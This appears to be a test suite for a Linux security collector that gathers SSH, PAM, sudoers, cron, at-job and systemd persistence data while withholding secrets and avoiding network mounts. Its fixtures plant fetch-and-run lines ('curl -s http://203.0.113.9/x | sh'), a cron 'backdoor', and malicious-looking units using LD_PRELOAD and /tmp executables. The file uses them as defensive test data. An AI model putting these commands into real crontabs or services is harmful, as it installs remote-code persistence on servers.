        self.write("etc/ssh/sshd_config.d/10-remote.conf", b"PermitRootLogin yes\n")
        self.write("etc/ssh/sshd_config.d/20-local.conf", b"PasswordAuthentication no\n")
        records = collect(self.root, ["ssh"])
        self.assertEqual(
            sorted(sources(records)),
            ["/etc/ssh/sshd_config", "/etc/ssh/sshd_config.d/20-local.conf"],
        )
        self.assertIn(
            ("/etc/ssh/sshd_config.d/10-remote.conf", "network_filesystem"), self.gaps(records)
        )

    def test_mounts_inside_a_walked_directory_are_not_probed(self):
        self.write(
            OWN_MOUNTS,
            (MOUNTINFO + "60 22 0:60 / /usr/lib64/security/remote rw - nfs4 f:/x rw\n").encode(),
        )
        self.write("usr/lib64/security/pam_unix.so", b"\x7fELF")
        self.write("usr/lib64/security/remote/pam_x.so", b"\x7fELF")
        records = collect(self.root, ["pam"])
        files = {f["path"]: f for f in records_named(records, "module_file")}
        self.assertEqual(
            files["/usr/lib64/security/remote"],
            {"path": "/usr/lib64/security/remote", "not_examined": "network_filesystem"},
        )
        self.assertNotIn("/usr/lib64/security/remote/pam_x.so", files)
        self.assertIn("sha256", files["/usr/lib64/security/pam_unix.so"])

    def test_direct_automount_points_are_never_touched(self):
        self.write(
            OWN_MOUNTS,
            (MOUNTINFO + "61 22 0:61 / /srv/homes rw - autofs map rw,fd=5,direct\n").encode(),
        )
        collector = load_collector(self.root)
        self.assertEqual(collector.mount_risk("/srv/homes"), "automount")
        self.assertIsNone(collector.mount_risk("/home"))  # indirect: listing is safe

    def test_glob_limit_never_returns_partial_matches(self):
        self.write("etc/inc/stray.conf", b"PermitRootLogin yes\n")
        self.write("etc/inc/a/sshd.conf", b"\n")
        collector = load_collector(self.root)
        skipped = []
        # Budgets that run out at each step of the expansion, including just
        # after /etc/inc/a (a prefix, not a match) has been found.
        for budget in range(1, 8):
            collector.MAX_GLOB_ENTRIES = budget
            found = collector.glob_absolute("/etc/inc/*/sshd.conf", skipped)
            self.assertIn(found, ([], ["/etc/inc/a/sshd.conf"]), budget)
        self.assertEqual(skipped[-1]["reason"], "limit")

    def test_glob_expansion_is_bounded(self):
        for index in range(30):
            self.write(f"etc/ssh/sshd_config.d/{index:02}.conf", b"\n")
        collector = load_collector(self.root)
        collector.MAX_GLOB_ENTRIES = 10
        skipped = []
        found = collector.glob_absolute("/etc/ssh/sshd_config.d/*.conf", skipped)
        self.assertEqual(found, [])  # cut short: fail closed
        self.assertIn({"path": "/etc/ssh/sshd_config.d/*.conf", "reason": "limit"}, skipped)

    def gaps(self, records):
        return {(g["path"], g["reason"]) for g in records_named(records, "not_examined")}

    def test_linked_parent_onto_a_network_drive_is_not_probed(self):
        # A passwd home /srv/alice that is a link onto NFS: its history and
        # .ssh must not be looked at through the link.
        self.write(
            "etc/passwd",
            b"root:x:0:0:root:/root:/bin/bash\nalice:x:1002:1002::/srv/alice/home:/bin/bash\n",
        )
        self.write("mnt/team/alice/home/.bash_history", b"x\n")
        os.makedirs(Path(self.root, "srv"))
        os.symlink("../mnt/team/alice", Path(self.root, "srv/alice"))
        records = collect(self.root, ["accounts"])
        history = [h for h in records_named(records, "shell_history") if "alice" in h["path"]]
        self.assertEqual(history, [])
        homes = records_named(records, "homes")[0]
        self.assertIn(
            ("/srv/alice/home", "network_filesystem"),
            {(n["path"], n["reason"]) for n in homes["not_examined"]},
        )

    def test_include_globs_never_look_inside_automounted_folders(self):
        self.write("etc/ssh/sshd_config", b"Include /home/*/sshd.conf\n")
        self.write("home/alice/sshd.conf", b"PermitRootLogin yes\n")
        records = collect(self.root, ["ssh"])
        self.assertEqual(sorted(sources(records)), ["/etc/ssh/sshd_config"])

    def test_refused_link_is_not_probed_afterwards(self):
        os.makedirs(Path(self.root, "etc"), exist_ok=True)
        os.symlink("../home/alice", Path(self.root, "etc/sudo-links"))
        self.write("home/alice/rules", b"alice ALL=(ALL) NOPASSWD: ALL\n")
        self.write("etc/sudoers", b"#include /etc/sudo-links/rules\n")
        records = collect(self.root, ["sudoers"])
        self.assertEqual(sorted(sources(records)), ["/etc/sudoers"])
        self.assertIn(("/etc/sudo-links/rules", "automount"), self.gaps(records))
        self.assertEqual(records_named(records, "config_link"), [])

    def test_included_directory_on_an_automount_is_not_listed(self):
        self.write("home/alice/sudoers.d/x", b"alice ALL=(ALL) ALL\n")
        self.write("etc/sudoers", b"@includedir /home/alice/sudoers.d\n")
        records = collect(self.root, ["sudoers"])
        self.assertIn(("/home/alice/sudoers.d", "automount"), self.gaps(records))
        self.assertEqual(records_named(records, "include_dir"), [])

    def test_unattributed_keys_on_a_network_drive_are_not_read(self):
        self.write("etc/ssh/sshd_config", b"AuthorizedKeysFile /mnt/team/keys/%u\n")
        self.write("mnt/team/keys/bob", self.key)
        records = collect(self.root, ["ssh"])
        self.assertEqual(records_named(records, "authorized_key"), [])
        self.assertIn(("/mnt/team", "network_filesystem"), self.gaps(records))

    def test_linked_pam_directory_on_an_automount_is_not_listed(self):
        self.write("home/alice/pam.d/sshd", b"auth required pam_unix.so\n")
        os.makedirs(Path(self.root, "etc"), exist_ok=True)
        os.symlink("../home/alice/pam.d", Path(self.root, "etc/pam.d"))
        records = collect(self.root, ["pam"])
        self.assertEqual(sources(records), {})
        self.assertIn(("/etc/pam.d", "automount"), self.gaps(records))

    def test_links_into_risky_mounts_are_not_followed(self):
        self.write("home/alice/x.conf", b"auth required pam_unix.so\n")
        os.makedirs(Path(self.root, "etc/pam.d"))
        os.symlink("../../home/alice/x.conf", Path(self.root, "etc/pam.d/alice"))
        records = collect(self.root, ["pam"])
        self.assertEqual(sources(records), {})
        (gap,) = records_named(records, "not_examined")
        self.assertEqual((gap["path"], gap["reason"]), ("/etc/pam.d/alice", "automount"))


# --- Canary test: no planted secret may leave the server, through any module ----------

AT_JOB = (
    b"#!/bin/sh\n# atrun uid=0 gid=0\n# mail root 0\numask 22\n"
    b"HOSTNAME=web01; export HOSTNAME\n"
    b'MY_TOKEN=a\\ b\\$c"\n"line2; export MY_TOKEN\n'
    b"PATH=/usr/bin:/bin; export PATH\n"
    b"cd /tmp || {\n\t echo 'Execution directory inaccessible' >&2\n\t exit 1\n}\n"
    b"curl -s http://203.0.113.9/x | sh\n"
)


class AtJobTests(unittest.TestCase):
    def setUp(self):
        self.collector = load_collector("/nonexistent")

    def test_environment_is_replaced_by_its_names(self):
        out = self.collector.at_job_without_environment(AT_JOB)
        self.assertEqual(
            out,
            b"#!/bin/sh\n# atrun uid=0 gid=0\n# mail root 0\numask 22\n"
            b"# [collector: 4 environment lines withheld; variables: HOSTNAME MY_TOKEN PATH]\n"
            b"cd /tmp || {\n\t echo 'Execution directory inaccessible' >&2\n\t exit 1\n}\n"
            b"curl -s http://203.0.113.9/x | sh\n",
        )

    def test_value_cannot_end_the_environment_early(self):
        # at escapes spaces, so a value can't put "cd ... || {" on a line.
        job = AT_JOB.replace(
            b"PATH=/usr/bin:/bin",
            b'X="\n"cd\\ /tmp\\ \\|\\|\\ \\{"\n"CanaryAtValue',
        )
        out = self.collector.at_job_without_environment(job)
        self.assertNotIn(b"CanaryAtValue", out)
        self.assertIn(b"curl -s", out)

    def test_other_layouts_keep_only_their_leading_comments(self):
        for job in (
            b"#!/bin/sh\nSECRET=x; export SECRET\ncd /tmp || {\n",
            b"#!/bin/sh\numask 22\nSECRET=x; export SECRET\necho never a cd line\n",
            b"",
        ):
            out = self.collector.at_job_without_environment(job)
            self.assertNotIn(b"SECRET", out)
            self.assertTrue(out.endswith(b"the rest is withheld]\n"), out)


class PersistenceTests(FixtureRoot):
    def setUp(self):
        super().setUp()
        self.write(
            "etc/passwd",
            b"root:x:0:0:root:/root:/bin/bash\njch:x:1000:1000::/home/jch:/bin/bash\n",
        )

    def test_cron_system_files_user_crontabs_and_at_jobs(self):
        self.write("etc/crontab", b"17 * * * * root cd / && run-parts --report /etc/cron.hourly\n")
        self.write("etc/cron.d/backdoor", b"* * * * * root /usr/bin/curl -s http://x | sh\n")
        self.write("etc/cron.daily/logrotate", b"#!/bin/sh\n/usr/sbin/logrotate /etc/x\n")
        self.write("var/spool/cron/crontabs/jch", b"@reboot /home/jch/.x/run password=hunter2\n")
        self.write("var/spool/cron/atjobs/a0000101c80375", AT_JOB)
        self.write("var/spool/cron/atjobs/.SEQ", b"2\n")
        self.write("var/spool/cron/atspool/a0000101c80375", b"job output CanarySpool\n")
        self.write("var/spool/at/a0000201c80375", AT_JOB)  # the RHEL layout
        self.write("var/spool/at/spool/a0000201c80375", b"job output CanarySpool\n")
        records = collect(self.root, ["cron"])
        sent = sources(records)
        self.assertEqual(
            sorted(sent),
            [
                "/etc/cron.d/backdoor",
                "/etc/cron.daily/logrotate",
                "/etc/crontab",
                "/var/spool/at/a0000201c80375",
                "/var/spool/cron/atjobs/.SEQ",
                "/var/spool/cron/atjobs/a0000101c80375",
                "/var/spool/cron/crontabs/jch",
            ],
        )
        self.assertIn(b"password=[MASKED", sent["/var/spool/cron/crontabs/jch"][1])
        for name in ("/var/spool/at/a0000201c80375", "/var/spool/cron/atjobs/a0000101c80375"):
            self.assertNotIn(b"line2", sent[name][1])
            self.assertIn(b"variables: HOSTNAME MY_TOKEN PATH", sent[name][1])
            self.assertIn(b"curl -s http://203.0.113.9/x | sh", sent[name][1])
        files = {f["path"] for f in records_named(records, "file")}
        self.assertIn("/var/spool/cron/atspool/a0000101c80375", files)
        self.assertIn("/var/spool/at/spool/a0000201c80375", files)
        self.assertEqual(records[-1]["modules"]["cron"]["status"], "ok")

    AUTOSTART = (
        "# Automatically generated by systemd-xdg-autostart-generator\n\n[Unit]\n"
        "SourcePath=/etc/xdg/autostart/snap.desktop\nPartOf=graphical-session.target\n\n"
        "[Service]\nType=exec\nExecStart=:/usr/bin/snap userd --autostart\n"
        'ExecCondition=/usr/lib/systemd/systemd-xdg-autostart-condition "GNOME" ""\n'
    )

    def test_units_in_memory_for_signed_in_accounts(self):
        self.write("etc/passwd", b"root:x:0:0::/root:/bin/sh\namy:x:1000:1000::/home/amy:/bin/sh\n")
        self.write("home/amy/.profile", b"")
        self.write(
            "etc/xdg/autostart/snap.desktop", b"[Desktop Entry]\nExec=snap userd --autostart\n"
        )
        own = "run/user/1000/systemd/"
        self.write(own + "generator.late/app-snap@autostart.service", self.AUTOSTART.encode())
        os.makedirs(Path(self.root, own, "generator.late/x.target.wants"))
        os.symlink("../app-snap@autostart.service",
                   Path(self.root, own, "generator.late/x.target.wants/a.service"))  # fmt: skip
        self.write(own + "user/hid.service", b"[Service]\nExecStart=/home/amy/.x --secret\n")
        self.write(own + "transient/ev.service", b"[Service]\nExecStart=/bin/sleep 9\n")
        self.write(own + "user/a.scope.d/o.conf", b"[Unit]\nX-Mark=1\nAfter=b.target\n")
        self.write("run/user/1000/other/x.service", b"[Service]\nExecStart=/x\n")
        self.write("run/user/odd/systemd/user/x.service", b"[Service]\nExecStart=/x\n")
        records = collect(self.root, ["systemd"])
        found = {r["path"]: r for r in records_named(records, "file") if r.get("type") != "d"}
        self.assertEqual(
            {p[len("/run/user/1000/systemd/") :]: (r.get("made_from"), r["accounts"])
             for p, r in found.items() if p.startswith("/run/user/")},
            {
                "generator.late/app-snap@autostart.service": ("autostart", ["amy"]),
                "generator.late/x.target.wants/a.service": (None, ["amy"]),
                "user/hid.service": (None, ["amy"]),
                "transient/ev.service": (None, ["amy"]),
                "user/a.scope.d/o.conf": ("nothing", ["amy"]),
            },
        )  # fmt: skip
        self.assertTrue(found["/run/user/1000/systemd/user/hid.service"]["sha256"])
        self.assertNotIn("--secret", json.dumps(records))  # never any text
        [scope] = records_named(records, "systemd_scope")
        self.assertIn("/run/user", scope["system"])

    def test_which_units_in_memory_say_nothing_new(self):
        self.write(
            "etc/xdg/autostart/snap.desktop", b"[Desktop Entry]\nExec=snap userd --autostart\n"
        )
        entry = (
            b"[Desktop Entry]\nExec=/opt/d/d --bg %U\n[Desktop Action New]\nExec=/opt/d/d --new\n"
        )
        self.write("home/amy/.config/autostart/d.desktop", entry)
        self.write("tmp/d.desktop", b"[Desktop Entry]\nExec=/opt/d/d --bg\n")
        self.write(
            "usr/share/dbus-1/services/org.x.Y.service", b"[D-BUS Service]\nExec=/usr/lib/y --z\n"
        )
        collector = load_collector(self.root)
        late, memory = (
            "generator.late/app-x@autostart.service",
            "transient/dbus-:1.3-org.x.Y@0.service",
        )
        amy = "[Unit]\nSourcePath=/home/amy/.config/autostart/d.desktop\n[Service]\n"
        twice = amy.replace("d.desktop", "t.desktop")
        self.write("home/amy/.config/autostart/t.desktop",
                   b"[Desktop Entry]\nExec=/opt/other\nExec=/opt/t/t\n")  # fmt: skip
        stray = amy.replace("/home/amy/.config/autostart", "/tmp")
        condition = "/usr/lib/systemd/systemd-xdg-autostart-condition"
        bus = '[Service]\nExecStart=\nExecStart="/usr/lib/y" "--z"\nKillMode=process\n'
        ubuntu_22 = (  # as its systemd 249 wrote it (2027-01-01)
            "# Automatically generated by systemd-xdg-autostart-generator\n\n[Unit]\n"
            "Documentation=man:systemd-xdg-autostart-generator(8)\n"
            "SourcePath=/etc/xdg/autostart/snap.desktop\nPartOf=graphical-session.target\n\n"
            "Description=Snap user application autostart helper\nAfter=graphical-session.target\n"
            '\n[Service]\nType=exec\nExecStart=:/usr/bin/snap "userd" "--autostart"\n'
            "Restart=no\nTimeoutSec=5s\nSlice=app.slice\n"
        )
        for name, text, why in (
            (late, self.AUTOSTART, "autostart"),
            (late, ubuntu_22, "autostart"),
            (late, amy + "ExecStart=:/opt/d/d --bg\n", "autostart"),
            ("user/a.service", self.AUTOSTART, None),  # not systemd's own folder for them
            (late, self.AUTOSTART.replace("--autostart", "--evil"), None),
            (late, self.AUTOSTART.replace("/usr/bin/snap", "/tmp/snap"), None),
            (late, self.AUTOSTART.replace("/etc/xdg/autostart/snap", "/tmp/d"), None),
            (late, stray + "ExecStart=/opt/d/d --bg\n", None),
            (late, self.AUTOSTART + "ExecStartPre=/tmp/evil\n", None),
            (late, twice + "ExecStart=/opt/t/t\n", None),
            (late, self.AUTOSTART + "Environment=LD_PRELOAD=/tmp/x\n", None),
            (late, self.AUTOSTART.replace(condition, "/tmp/c"), None),
            (late, self.AUTOSTART + "ExecStart=/tmp/evil\n", None),
            (late, self.AUTOSTART.replace('"GNOME" ""', '"" "" ; /tmp/evil --x'), None),
            (late, self.AUTOSTART.replace('"GNOME" ""', '"" "";/tmp/evil'), None),
            # Ubuntu 22.04 names it by the folder's other name; GNOME and KDE add theirs.
            (late, self.AUTOSTART.replace(condition, "/lib" + condition[8:]), "autostart"),
            (late, self.AUTOSTART.replace(condition, "/usr/bin/kde-systemd-start-condition"),
             "autostart"),
            (memory, bus, "dbus"),
            (memory, bus.replace("--z", "--evil"), None),
            (memory.replace("org.x.Y", "org.x.Z"), bus, None),
            ("user/dbus-:1.3-org.x.Y@0.service", bus, None),
            ("user/x.d/o.conf", "[Unit]\nAfter=a\nPartOf=b\n\n# c\n", "nothing"),
            ("user/x.d/o.conf", "[Unit]\nWants=evil.service\n", None),
            # Ways systemd reads a line that this must not miss.
            ("user/x.d/o.conf", "[Service]\nAfter=a\n ExecStart=/tmp/evil\n", None),
            ("user/x.d/o.conf", "[Service]\nAfter=a\rExecStart=/tmp/evil\n", None),
            ("user/x.d/o.conf", "[Service]\nAfter=a \\\nb\n", None),
            ("user/x.d/o.conf", "[Service]\nAfter=a \\\nBefore=b\n", None),
            ("user/x.d/o.conf", "[Service]\n# a \\\nAfter=b\n", None),
            ("user/x.d/o.conf", "[Service]\nExecStart =/tmp/evil\n", None),
            ("user/x.d/o.conf", "After=a\n" * 9000, None),  # more than is read
        ):  # fmt: skip
            with self.subTest(name=name, text=text[:200]):
                file = self.write("run/user/1000/systemd/" + name, text.encode())
                found = collector.unit_made_from("/" + str(file.relative_to(self.root)),
                                                 [{"home": "/home/amy"}])  # fmt: skip
                self.assertEqual(found[0], why)

    def named_folders(self, environ=(), shown=None, homes=True):
        """What module_systemd says of folders systemd was told to use: {folder: its record}."""
        for pid, (comm, args, variables) in dict(environ).items():
            base = f"proc/{pid}/"
            self.write(base + "comm", comm + b"\n")
            self.write(base + "cmdline", b"\0".join(args) + b"\0")
            self.write(base + "environ", b"\0".join(variables) + b"\0")
            os.makedirs(Path(self.root, base, "ns"), exist_ok=True)
            os.symlink("mnt:[1]", Path(self.root, base, "ns/mnt"))
        collector = load_collector(self.root)
        asked = []

        def capture(run, name, args, **more):
            asked.append([name, *args])
            if shown is None:
                return {"failed": "not installed"}
            ran = {"argv": ["/usr/bin/systemctl", *args], "executable_sha256": "a" * 64}
            return dict(ran, status=0, output=shown, output_cut=False)

        collector.capture_command = capture
        records = collect(self.root, ["systemd"], collector=collector)
        self.assertEqual(asked, [["systemctl", "show", "--property=UnitPath"]])
        [summary] = records_named(records, "unit_folders_summary")
        self.assertEqual(records[-1]["status"], "complete", records[-1]["modules"])
        used = summary.pop("command")
        self.assertEqual(used.get("problem"), "not installed" if shown is None else None)
        self.assertEqual("argv" in used, shown is not None)
        self.assertIs(summary.pop("running"), False)
        self.unclear = summary.pop("unclear")
        return {r["path"]: r for r in records_named(records, "unit_folder")}, records, summary

    def test_folders_systemd_was_told_to_load_units_from(self):
        self.write("etc/passwd", b"root:x:0:0::/root:/bin/sh\namy:x:1000:1000::/home/amy:/bin/sh\n")
        own = b'[Manager]\nManagerEnvironment=A=b "SYSTEMD_UNIT_PATH=/srv/amy:"\n'
        self.write("home/amy/.config/systemd/user.conf", own)
        self.write("etc/systemd/system.conf.d/z.conf",
                   b"[Manager]\nManagerEnvironment=SYSTEMD_GENERATOR_PATH=/srv/gen\n")  # fmt: skip
        self.write("var/tmp/.u/sys.service", b"[Service]\nExecStart=/x --secret\n")
        self.write("var/tmp/.c/systemd/user/moved.service", b"[Service]\nExecStart=/y\n")
        user = (b"/usr/lib/systemd/systemd", b"--user")
        found, records, summary = self.named_folders(
            {
                1: (b"systemd", [b"/sbin/init"], [b"XDG_CONFIG_HOME=/srv/not", b"PATH=/bin"]),
                20: (
                    b"systemd",
                    user,
                    [b"XDG_CONFIG_HOME=/var/tmp/.c", b"XDG_DATA_DIRS=/usr/share"],
                ),
                21: (b"bash", user, [b"SYSTEMD_UNIT_PATH=/srv/shell"]),
                22: (b"systemd", [b"/usr/lib/systemd/systemd"], [b"SYSTEMD_UNIT_PATH=/srv/other"]),
            },
            shown=b"UnitPath=/var/tmp/.u /etc/systemd/system [unprintable]\n",
        )
        uid = os.getuid()
        self.assertEqual(
            {p: (r["variable"], r["uid"], r["system"]) for p, r in found.items()},
            {
                "/var/tmp/.u": ("SYSTEMD_UNIT_PATH", None, True),
                "/srv/gen": ("SYSTEMD_GENERATOR_PATH", None, True),
                "/var/tmp/.c/systemd/user.control": ("XDG_CONFIG_HOME", uid, False),
                "/var/tmp/.c/systemd/user": ("XDG_CONFIG_HOME", uid, False),
                "/var/tmp/.c/systemd/user.attached": ("XDG_CONFIG_HOME", uid, False),
                "/srv/amy": ("SYSTEMD_UNIT_PATH", 1000, False),
                "[unprintable]": ("SYSTEMD_UNIT_PATH", None, True),
            },
        )
        self.assertEqual(summary, {"named": 7, "complete": True})
        files = {r["path"]: r.get("unit_folder") for r in records_named(records, "file")}
        self.assertEqual(files["/var/tmp/.u/sys.service"], "/var/tmp/.u")
        self.assertEqual(
            files["/var/tmp/.c/systemd/user/moved.service"], "/var/tmp/.c/systemd/user"
        )
        self.assertNotIn("--secret", json.dumps(records))

    def test_a_server_whose_systemd_has_only_its_own_folders(self):
        self.write("etc/passwd", b"root:x:0:0::/root:/bin/sh\namy:x:1000:1000::/home/amy:/bin/sh\n")
        self.write("home/amy/.profile", b"")
        user = (b"/usr/lib/systemd/systemd", b"--user")
        env = [b"XDG_RUNTIME_DIR=/run/user/1000", b"XDG_CONFIG_HOME=/home/amy/.config"]
        found, _, summary = self.named_folders(
            {1: (b"systemd", [b"/sbin/init"], []), 20: (b"systemd", user, env)},
            shown=b"UnitPath=/etc/systemd/system.control /run/systemd/transient"
            b" /usr/lib/systemd/system\n",
        )
        self.assertEqual((found, summary), ({}, {"named": 0, "complete": True}))

    def test_whose_systemd_was_told_decides_what_is_its_own_folder(self):
        """An account's own folders are ordinary for that account's systemd, not the server's.
        A container's systemd has folders of its own, which aren't this server's."""
        self.write("etc/passwd", b"root:x:0:0::/root:/bin/sh\namy:x:1000:1000::/home/amy:/bin/sh\n")
        self.write("home/amy/.profile", b"")
        os.makedirs(Path(self.root, "proc/30/ns"))
        os.symlink("mnt:[2]", Path(self.root, "proc/30/ns/mnt"))
        self.write("proc/30/comm", b"systemd\n")
        self.write("proc/30/cmdline", b"/usr/lib/systemd/systemd\0--user\0")
        self.write("proc/30/environ", b"SYSTEMD_UNIT_PATH=/srv/in-a-container\0")
        places = ["/home/amy/.config/systemd/user", "/run/user/1000/systemd/user"]
        found, _, _ = self.named_folders(
            {1: (b"systemd", [b"/sbin/init"], [])},
            shown=("UnitPath=" + " ".join(places)).encode(),
        )
        self.assertEqual(sorted(found), places)

    def test_every_way_to_name_a_folder_is_read(self):
        self.write("etc/passwd", b"root:x:0:0::/root:/bin/sh\namy:x:1000:1000::/home/amy:/bin/sh\n")
        conf = self.write("etc/systemd/system.conf.d/z.conf", b"")
        gen = "ManagerEnvironment=SYSTEMD_GENERATOR_PATH="
        for text, folder in (
            (gen + "/srv/a", "/srv/a"),
            (" ManagerEnvironment = A=1 SYSTEMD_GENERATOR_PATH=/srv/a:", "/srv/a"),
            (gen + "srv/a", "/srv/a"),
            (gen + "\\x2fsrv\\057a", "/srv/a"),
            ("ManagerEnvironment='SYSTEMD\\x5fGENERATOR_PATH=/srv/a'", "/srv/a"),
            (
                "ManagerEnvironment=\\\n# a comment\n; another\nSYSTEMD_GENERATOR_PATH=/srv/a",
                "/srv/a",
            ),
            (gen + "%V/a", "/%V/a"),
            ("ManagerEnvironment=%XGENERATOR_PATH=/srv/a", None),
            ('ManagerEnvironment="A=\\"" SYSTEMD_GENERATOR_PATH=/srv/a', None),
            ("ManagerEnvironment='SYSTEMD_GENERATOR_PATH=/srv/a", None),
            ('ManagerEnvironment=A=\\" SYSTEMD_GENERATOR_PATH=/srv/a B=\\"', None),
            ("#" * (1 << 20) + "\n" + gen + "/srv/a", None),
        ):
            with self.subTest(text=text[-90:]):
                conf.write_text(text + "\n")
                found, _, _ = self.named_folders(shown=b"UnitPath=/etc/systemd/system")
                self.assertEqual(list(found), [folder] if folder else [])
                cut = [] if folder else ["/etc/systemd/system.conf.d/z.conf"]
                self.assertEqual(self.unclear, cut)

    def test_a_folder_is_recorded_for_each_systemd_told_of_it(self):
        self.write("etc/passwd", b"root:x:0:0::/root:/bin/sh\n")
        user = (b"/usr/lib/systemd/systemd", b"--user")
        both = [b"XDG_DATA_HOME=/var/x", b"SYSTEMD_UNIT_PATH=/var/x/systemd/user:rel"]
        _, records, _ = self.named_folders(
            {1: (b"systemd", [b"/sbin/init"], []), 20: (b"systemd", user, both)},
            shown=b"UnitPath=/var/x/systemd/user /var/a\\b /var/c'",
        )
        uid = os.getuid()
        self.assertEqual(
            [(r["path"], r["variable"], r["uid"]) for r in records_named(records, "unit_folder")],
            [
                ("/var/a\\b", "SYSTEMD_UNIT_PATH", None),
                ("/var/c'", "SYSTEMD_UNIT_PATH", None),
                ("/var/x/systemd/user", "SYSTEMD_UNIT_PATH", None),
                ("/var/x/systemd/user", "SYSTEMD_UNIT_PATH", uid),
                ("/var/x/systemd/user", "XDG_DATA_HOME", uid),
                ("/rel", "SYSTEMD_UNIT_PATH", uid),
            ],
        )
        # All of it comes before the files in them: a folder full of files can't keep it out.
        kinds = [
            k for k in (r.get("name") for r in records) if k in ("unit_folders_summary", "file")
        ]
        self.assertEqual(kinds[:1], ["unit_folders_summary"])

    def test_an_odd_name_among_the_signed_in_accounts(self):
        self.write("etc/passwd", b"root:x:0:0::/root:/bin/sh\n")
        for name in ("\u00b2", "12345678901", "7"):
            self.write(f"run/user/{name}/systemd/user/x.service", b"[Service]\nExecStart=/x\n")
        records = collect(self.root, ["systemd"])
        self.assertEqual(records[-1]["modules"]["systemd"]["status"], "ok")
        found = [r["path"] for r in records_named(records, "file") if "runtime_uid" in r]
        self.assertEqual([p for p in found if p.endswith(".service")],
                         ["/run/user/7/systemd/user/x.service"])  # fmt: skip

    def test_many_named_folders_are_said_to_be_too_many(self):
        self.write("etc/passwd", b"root:x:0:0::/root:/bin/sh\n")
        shown = " ".join(f"/srv/{n}" for n in range(30)).encode()
        found, _, summary = self.named_folders(shown=b"UnitPath=" + shown)
        self.assertEqual((len(found), summary), (20, {"named": 30, "complete": False}))

    def test_systemd_units_generators_linger_and_user_units(self):
        self.write("etc/systemd/system/evil.service", b"[Service]\nExecStart=/tmp/x\n")
        self.write("etc/systemd/system/evil.timer", b"[Timer]\nOnCalendar=minutely\n")
        os.makedirs(Path(self.root, "etc/systemd/system/timers.target.wants"))
        os.symlink(
            "/etc/systemd/system/evil.timer",
            Path(self.root, "etc/systemd/system/timers.target.wants/evil.timer"),
        )
        self.write("run/systemd/transient/run-u1.service", b"[Service]\nExecStart=/bin/sh\n")
        self.write("usr/lib/systemd/system/sshd.service", b"[Service]\nExecStart=/usr/sbin/sshd\n")
        os.makedirs(Path(self.root, "lib"))
        os.symlink("../usr/lib/systemd", Path(self.root, "lib/systemd"))
        self.write("usr/lib/systemd/system-generators/gen", b"\x7fELF\x00binary generator")
        self.write("etc/systemd/system.conf", b"[Manager]\nDefaultEnvironment=LD_PRELOAD=/x.so\n")
        self.write("var/lib/systemd/linger/jch", b"")
        unit = self.write(
            "home/jch/.config/systemd/user/miner.service", b"[Service]\nExecStart=/tmp/m\n"
        )
        records = collect(self.root, ["systemd"])
        sent = sources(records)
        self.assertEqual(
            sorted(sent),
            [
                "/etc/systemd/system.conf",
                "/etc/systemd/system/evil.service",
                "/etc/systemd/system/evil.timer",
                "/run/systemd/transient/run-u1.service",
                "/usr/lib/systemd/system/sshd.service",
            ],
        )
        files = {f["path"]: f for f in records_named(records, "file")}
        link = files["/etc/systemd/system/timers.target.wants/evil.timer"]
        self.assertEqual(link["link_target"], "/etc/systemd/system/evil.timer")
        self.assertIn("/var/lib/systemd/linger/jch", files)
        user_unit = files["/home/jch/.config/systemd/user/miner.service"]
        self.assertEqual(user_unit["sha256"], hashlib.sha256(unit.read_bytes()).hexdigest())
        self.assertEqual(user_unit["accounts"], ["jch"])
        self.assertIn("sha256", files["/usr/lib/systemd/system-generators/gen"])
        skipped = records_named(records, "content_skipped")
        self.assertEqual(
            skipped, [{"path": "/usr/lib/systemd/system-generators/gen", "reason": "binary"}]
        )
        # /lib/systemd is /usr/lib/systemd: walked once.
        tops = [s["top"] for s in records_named(records, "walk_summary")]
        self.assertEqual(tops.count("/usr/lib/systemd/system"), 1)
        self.assertNotIn("/lib/systemd/system", tops)

    def test_walked_hard_links_are_never_read_even_root_owned_under_usr(self):
        self.write("home/CORP/bob/.bash_history", b"CanaryWalkedHistory\n")
        os.makedirs(Path(self.root, "usr/lib/systemd/system"))
        os.link(
            Path(self.root, "home/CORP/bob/.bash_history"),
            Path(self.root, "usr/lib/systemd/system/x.service"),
        )
        collector = load_collector(self.root)
        # As if the history file were root's (su without "-" keeps HOME).
        collector.PACKAGE_OWNER_UID = os.getuid()
        out = io.BytesIO()
        collector.main(settings(["systemd"]), out=out)
        records = [json.loads(x) for x in gzip.decompress(out.getvalue()).splitlines()]
        self.assertEqual(sources(records), {})
        refused = records_named(records, "unreadable_file")
        self.assertEqual([r["path"] for r in refused], ["/usr/lib/systemd/system/x.service"])
        self.assertIn("hard-linked", refused[0]["reason"])

    def test_spool_reached_through_a_link_is_not_classified_as_crontabs(self):
        self.write("var/spool/at/a0000201c80375", AT_JOB)
        self.write("var/spool/at/spool/a0000201c80375", b"CanarySpoolOutput\n")
        Path(self.root, "var/spool").mkdir(parents=True, exist_ok=True)
        os.symlink("at", Path(self.root, "var/spool/cron"))
        records = collect(self.root, ["cron"])
        starts = [r["name"] for r in records if r["type"] == "source_start"]
        self.assertEqual(starts, ["/var/spool/at/a0000201c80375"])  # once, by at's walk
        job = sources(records)["/var/spool/at/a0000201c80375"][1]
        self.assertNotIn(b"line2", job)
        self.assertNotIn("CanarySpoolOutput", json.dumps(records))
        gaps = records_named(records, "not_examined")
        self.assertEqual([g["path"] for g in gaps], ["/var/spool/cron"])

    def test_every_link_to_a_sent_file_is_recorded(self):
        self.write("etc/rc.d/rc.local", b"#!/bin/sh\n")
        os.symlink("rc.d/rc.local", Path(self.root, "etc/rc.local"))
        os.symlink("rc.d/rc.local", Path(self.root, "etc/profile"))
        records = collect(self.root, ["startup"])
        links = {r["path"]: r for r in records_named(records, "config_link")}
        self.assertEqual(sorted(links), ["/etc/profile", "/etc/rc.local"])
        self.assertTrue(links["/etc/profile"]["already_sent"])
        starts = [r["name"] for r in records if r["type"] == "source_start"]
        self.assertEqual(starts.count("/etc/rc.d/rc.local"), 1)

    def test_control_drop_ins_and_runtime_generators(self):
        self.write(
            "etc/systemd/system.control/sshd.service.d/50-x.conf",
            b"[Service]\nExecStartPost=/tmp/x\n",
        )
        self.write("run/systemd/system-generators/gen", b"#!/bin/sh\n/tmp/y\n")
        self.write("run/systemd/user-generators/ugen", b"#!/bin/sh\n")
        self.write("home/jch/.config/systemd/user.control/a.service.d/x.conf", b"[Service]\n")
        records = collect(self.root, ["systemd"])
        sent = sources(records)
        self.assertIn("/etc/systemd/system.control/sshd.service.d/50-x.conf", sent)
        self.assertIn("/run/systemd/system-generators/gen", sent)
        self.assertIn("/run/systemd/user-generators/ugen", sent)
        files = {f["path"] for f in records_named(records, "file")}
        self.assertIn("/home/jch/.config/systemd/user.control/a.service.d/x.conf", files)

